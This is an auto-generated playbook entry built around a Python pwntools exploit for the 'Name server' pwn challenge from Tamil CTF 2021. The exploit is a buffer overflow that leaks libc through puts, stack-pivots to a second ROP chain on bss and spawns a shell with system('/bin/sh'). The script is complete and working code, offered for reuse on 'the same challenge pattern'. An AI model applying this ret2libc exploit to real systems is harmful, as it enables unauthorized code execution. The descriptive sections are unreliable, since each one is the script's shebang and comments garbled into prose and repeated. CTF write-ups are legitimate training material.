# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-10B446C7F9A68531`
> Repository: nobodyisnobody/write-ups
> Original path: Tamil.CTF.2021/pwn/Name.server/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Tamil.CTF.2021/pwn/Name.server/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Tamil.CTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- we dump puts got entry, then wait for a second rop payload that we put on bss, then pivot to it receive puts got entry value, and calculate libc base with it

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- we dump puts got entry, then wait for a second rop payload that we put on bss, then pivot to it receive puts got entry value, and calculate libc base with it

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- we dump puts got entry, then wait for a second rop payload that we put on bss, then pivot to it receive puts got entry value, and calculate libc base with it

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF('./name-serv')
libc = ELF('./libc.so.6')
rop = ROP(exe)

host, port = "{target_ip}", "9001"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

buff = exe.bss(0xc00) & 0xfffffffffffffff0			# a buffer on bss

# we dump puts got entry, then wait for a second rop payload that we put on bss, then pivot to it
rop.puts(exe.got['puts'])
rop.ret2csu(0,buff,0x100,call=exe.got['read'], rbp=(buff-8))
rop.call(rop.find_gadget(['leave','ret']))

p.sendlineafter('name: ', b'A'*0x28+rop.chain())

# receive puts got entry value, and calculate libc base with it
libc.address = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00')) - 0x875a0
print('libc base = '+hex(libc.address))

# send a onegadget address as the rop second payload
rop2 = ROP(exe)
rop2.call(libc.symbols['system'], [buff+24])
rop2.raw(u64('/bin/sh\x00'))
p.send(rop2.chain())

# and we got shell
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `Tamil.CTF.2021/pwn/Name.server/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/Tamil.CTF.2021/pwn/Name.server/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
